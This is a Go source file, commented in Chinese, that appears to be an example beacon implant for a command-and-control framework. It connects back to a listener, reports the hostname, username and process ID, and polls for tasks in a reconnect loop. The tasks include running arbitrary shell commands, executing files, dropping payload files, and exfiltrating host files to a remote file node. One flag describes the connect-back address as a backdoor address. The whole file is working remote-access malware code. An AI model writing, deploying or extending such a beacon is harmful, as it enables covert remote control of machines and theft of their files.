// Command beacon-tcp 是与 examples/listener-tcp 成对的最小 beacon 示例。
//
// 回连协议是行分隔 JSON（hello / poll / result）——**示例私有协议，不是平台
// 契约**：换成你自己的传输（TCP/UDP/DNS/HTTP…）只需替换 runLoop 里的帧收发，
// 任务解析与执行逻辑全部来自 sdk/beaconsdk。对接规范见 spec/beacon-development.md。
//
// 演示内容：
//   - 如实上报 caps：示例只实现 0xA5/0xA6 文件收发，因此只声明
//     file_cred_v1 / file_proto_v2（0xA1 命令不需要 caps；未实现的能力
//     一律不声明，master 的 fail-closed 才不会下发做不到的任务）；
//   - 0xA1 命令执行、0x002 调整心跳（结果携带新 sleep）、0x001 下线；
//   - 0xA5 / 0xA6 经 beaconsdk.FSClient 对接真实 fileworker（凭据握手 + 分片）；
//   - 未知任务类型统一回报「不支持该功能」并继续运行；
//   - 全部任务体带 recover 兜底、结果回带令牌（token）。
//
// 运行（先启动 examples/listener-tcp）：
//
//	go run ./examples/beacon-tcp -addr 127.0.0.1:27901
//
// 文件收发需要文件节点的数据面路由（任务内容只带地址与凭据，路由是 beacon
// 自己的配置）：-pull-route / -push-route 传入；不传时文件任务回报未配置。
package main

import (
	"bufio"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"flag"
	"fmt"
	"log"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"time"

	"xuantong/sdk/beaconsdk"
)

// wireIn / wireOut 与 listener-tcp 的示例线协议一致。
type wireOut struct {
	Kind   string             `json:"kind"`
	Host   beaconsdk.HostInfo `json:"host,omitempty"`
	Result beaconsdk.Result   `json:"result,omitempty"`
}
type wireIn struct {
	Kind    string          `json:"kind"`
	Task    *beaconsdk.Task `json:"task,omitempty"`
	Message string          `json:"message,omitempty"`
}

type config struct {
	addr      string
	pullRoute string
	pushRoute string
	interval  int
}

func main() {
	cfg := config{}
	flag.StringVar(&cfg.addr, "addr", "127.0.0.1:27901", "监听器示例的后门回连地址")
	flag.StringVar(&cfg.pullRoute, "pull-route", "", "文件面 HTTP 拉取路由（对接真实 fileworker 时必填，如 /<前缀>/<uuid>）")
	flag.StringVar(&cfg.pushRoute, "push-route", "", "文件面 HTTP 推送路由")
	flag.IntVar(&cfg.interval, "interval", 5, "心跳间隔秒数（0x002 可在线调整）")
	flag.Parse()

	sleep := cfg.interval
	for {
		if err := runLoop(cfg, &sleep); err != nil {
			log.Printf("连接断开：%v（3 秒后重连）", err)
		}
		time.Sleep(3 * time.Second)
	}
}

// runLoop 维持一条连接：上线 → 周期 poll → 处理任务 → 回报结果。
// 返回错误表示连接不可用，由外层重连。
func runLoop(cfg config, sleep *int) error {
	conn, err := net.DialTimeout("tcp", cfg.addr, 10*time.Second)
	if err != nil {
		return fmt.Errorf("拨号失败：%w", err)
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Time{}) // 关闭读超时：由心跳节奏控制

	enc := json.NewEncoder(conn)
	scanner := bufio.NewScanner(conn)
	scanner.Buffer(make([]byte, 0, 4*1024*1024), 4*1024*1024)

	if err := enc.Encode(wireOut{Kind: "hello", Host: hostInfo(*sleep)}); err != nil {
		return fmt.Errorf("上线失败：%w", err)
	}
	if err := readAck(scanner, "上线"); err != nil {
		return err
	}
	log.Printf("已上线：%s（caps=%s）", beaconsdkHostID(), hostInfo(*sleep).Caps)

	for {
		if err := enc.Encode(wireOut{Kind: "poll"}); err != nil {
			return fmt.Errorf("poll 发送失败：%w", err)
		}
		if !scanner.Scan() {
			return fmt.Errorf("连接关闭")
		}
		var in wireIn
		if err := json.Unmarshal(scanner.Bytes(), &in); err != nil {
			return fmt.Errorf("坏帧：%w", err)
		}
		switch in.Kind {
		case "none":
			time.Sleep(time.Duration(*sleep) * time.Second)
		case "task":
			if in.Task == nil {
				continue
			}
			// 任务体一律带 recover 兜底：单任务崩溃只回执失败，不带走进程。
			result := runGuarded(*in.Task, cfg, sleep)
			if err := enc.Encode(wireOut{Kind: "result", Result: result}); err != nil {
				return fmt.Errorf("结果发送失败：%w", err)
			}
			// 监听器对 result 回 ok；必须消费，否则下一轮 poll 会读到这条
			// 迟到的应答，poll 与应答错位（示例协议是严格一问一答）。
			if err := readAck(scanner, "结果回执"); err != nil {
				return err
			}
			if in.Task.Type == beaconsdk.TaskExit {
				// 0x001：回报送达后退出。
				log.Println("收到下线任务，退出")
				os.Exit(0)
			}
		case "err":
			return fmt.Errorf("监听器回报错误：%s", in.Message)
		}
	}
}

// readAck 读取监听器对 hello / result 的应答：只接受 ok，err 转成错误，
// 其它帧视为协议错位（说明发收没有严格一问一答）。
func readAck(scanner *bufio.Scanner, what string) error {
	if !scanner.Scan() {
		return fmt.Errorf("%s应答缺失：连接关闭", what)
	}
	var out wireIn
	if err := json.Unmarshal(scanner.Bytes(), &out); err != nil {
		return fmt.Errorf("%s应答坏帧：%w", what, err)
	}
	switch out.Kind {
	case "ok":
		return nil
	case "err":
		return fmt.Errorf("监听器拒绝%s：%s", what, out.Message)
	default:
		return fmt.Errorf("%s应答类型不符：%q（发收未保持一问一答）", what, out.Kind)
	}
}

// runGuarded 执行一条任务并返回带令牌的结果；panic 转失败回执。
// 0x002 的结果携带新的 sleep（监听器据此刷新在线窗口）。
func runGuarded(task beaconsdk.Task, cfg config, sleep *int) (result beaconsdk.Result) {
	result = beaconsdk.Result{ID: task.ID, Time: task.Time}
	defer func() {
		if r := recover(); r != nil {
			result.Result = fmt.Sprintf("任务执行异常：%v", r)
		}
	}()
	result.Result = execute(task, cfg, sleep)
	if task.Type == beaconsdk.TaskSetSleep {
		result.Sleep = *sleep
	}
	return result
}

// execute 按任务类型分派。未实现的类型统一回报「不支持该功能」。
func execute(task beaconsdk.Task, cfg config, sleep *int) string {
	switch task.Type {
	case beaconsdk.TaskSetSleep:
		v, err := beaconsdk.ParseSleepSeconds(task.Content)
		if err != nil {
			return "更新睡眠时间失败：" + err.Error()
		}
		*sleep = v
		return fmt.Sprintf("更新睡眠时间成功！当前睡眠时间为：%d 秒", v)
	case beaconsdk.TaskCommand:
		return execCommand(task.Content)
	case beaconsdk.TaskExecFile:
		return execFile(task.Content)
	case beaconsdk.TaskDeliver:
		return deliverFile(task, cfg)
	case beaconsdk.TaskExfil:
		return exfilFile(task, cfg)
	case beaconsdk.TaskExit:
		return "主机下线成功！"
	default:
		return beaconsdk.UnsupportedNotice
	}
}

// execCommand 执行命令并回显 stdout/stderr 与退出码（0xA1）。
func execCommand(command string) string {
	var cmd *exec.Cmd
	if runtime.GOOS == "windows" {
		cmd = exec.Command("cmd", "/C", command)
	} else {
		cmd = exec.Command("/bin/sh", "-c", command)
	}
	out, err := cmd.CombinedOutput()
	sb := strings.Builder{}
	sb.Write(out)
	if err != nil {
		fmt.Fprintf(&sb, "\n退出状态：%v", err)
	}
	return sb.String()
}

// execFile 直接执行程序并回显 stdout/stderr 与退出码（0xB2）。
func execFile(content string) string {
	f, err := beaconsdk.ParseExecFile(content)
	if err != nil {
		return err.Error()
	}
	cmd := exec.Command(f.Path, strings.Fields(f.Args)...)
	out, runErr := cmd.CombinedOutput()
	sb := strings.Builder{}
	sb.Write(out)
	if runErr != nil {
		fmt.Fprintf(&sb, "\n退出状态：%v", runErr)
	}
	return sb.String()
}

// deliverFile 把文件节点的对象拉取落地（0xA5）。
func deliverFile(task beaconsdk.Task, cfg config) string {
	d, err := beaconsdk.ParseDeliver(task.Content)
	if err != nil {
		return err.Error()
	}
	if cfg.pullRoute == "" {
		return "文件投递失败：未配置 -pull-route（beacon 自己的文件面路由）"
	}
	if err := os.MkdirAll(d.TargetDir, 0o755); err != nil {
		return "目标目录创建失败：" + err.Error()
	}
	dest, err := os.OpenFile(filepath.Join(d.TargetDir, d.Filename), os.O_WRONLY|os.O_CREATE|os.O_TRUNC, 0o644)
	if err != nil {
		return "打开落地文件失败：" + err.Error()
	}
	defer dest.Close()

	client := beaconsdk.NewFSClient(d.Server, cfg.pullRoute)
	if err := client.Handshake(d.Credential, beaconsdk.FSOpPull); err != nil {
		return "文件节点握手失败：" + err.Error() // 错误文本不含凭据（客户端保证）
	}
	if err := client.PullObject(dest, client.TotalSize()); err != nil {
		return "文件投递失败：" + err.Error()
	}
	return "上传成功！"
}

// exfilFile 把主机文件回传到文件节点（0xA6）。
func exfilFile(task beaconsdk.Task, cfg config) string {
	e, err := beaconsdk.ParseExfil(task.Content)
	if err != nil {
		return err.Error()
	}
	if cfg.pushRoute == "" {
		return "文件回传失败：未配置 -push-route（beacon 自己的文件面路由）"
	}
	info, err := os.Stat(e.TargetPath)
	if err != nil {
		return "目标文件信息获取失败：" + err.Error()
	}
	if info.Size() == 0 {
		return "目标文件：" + e.TargetPath + " 是一个空文件，无法下载"
	}
	file, err := os.Open(e.TargetPath)
	if err != nil {
		return "打开待回传文件失败:" + err.Error()
	}
	defer file.Close()

	client := beaconsdk.NewFSClient(e.Server, cfg.pushRoute)
	if err := client.Handshake(e.Credential, beaconsdk.FSOpPush); err != nil {
		return "文件节点握手失败：" + err.Error()
	}
	if _, err := client.PushObject(file, info.Size(), filepath.Base(e.TargetPath), ""); err != nil {
		return "文件回传失败：" + err.Error()
	}
	return "下载成功！"
}

// hostInfo 构造上线信息：caps 如实声明、beacon_id 跨重启稳定。
//
// 只声明本示例真正实现的能力：0xA5/0xA6 需要 file_cred_v1 + file_proto_v2。
// proc_list_v2 / proc_kill_v1 / dp_key_v1 / proxy_stream_key_v1 / data_cipher_v3
// 等能力本示例没有实现对应任务，声明了只会让 master 下发无法执行的任务。
func hostInfo(sleep int) beaconsdk.HostInfo {
	caps, err := beaconsdk.Caps(
		beaconsdk.CapFileCredV1,
		beaconsdk.CapFileProtoV2,
	)
	if err != nil {
		log.Fatalf("caps 拼装失败：%v", err)
	}
	hostname, _ := os.Hostname()
	username := ""
	if u, uerr := osUser(); uerr == nil {
		username = u
	}
	return beaconsdk.HostInfo{
		Id:              beaconsdkHostID(),
		BeaconId:        beaconsdkHostID(),
		Hostname:        hostname,
		Username:        username,
		OsVersion:       runtime.GOOS + " " + runtime.Version(),
		OsType:          runtime.GOOS,
		Cpu:             runtime.GOARCH,
		LocalIp:         "未知",
		RemoteIp:        "none",
		CodeType:        "Golang",
		SleepTime:       fmt.Sprintf("%d", sleep),
		Remark:          "暂无备注",
		Current_Process: fmt.Sprintf("%d", os.Getpid()),
		Caps:            caps,
	}
}

// beaconsdkHostID 派生跨重启稳定的主机标识（示例口径：hostname|user 摘要）。
// 生产实现应采用更难碰撞的主机指纹——派生方式由你的监听器定义并保持一致。
func beaconsdkHostID() string {
	hostname, _ := os.Hostname()
	user, _ := osUser()
	return shortDigest("example-tcp|" + hostname + "|" + user)
}

func osUser() (string, error) {
	if runtime.GOOS == "windows" {
		if v := os.Getenv("USERNAME"); v != "" {
			return v, nil
		}
		return "", fmt.Errorf("USERNAME 为空")
	}
	if v := os.Getenv("USER"); v != "" {
		return v, nil
	}
	return "", fmt.Errorf("USER 为空")
}

// shortDigest 取输入 SHA-256 的前 32 个 hex 字符做演示级标识。
func shortDigest(s string) string {
	sum := sha256.Sum256([]byte(s))
	return hex.EncodeToString(sum[:])[:32]
}
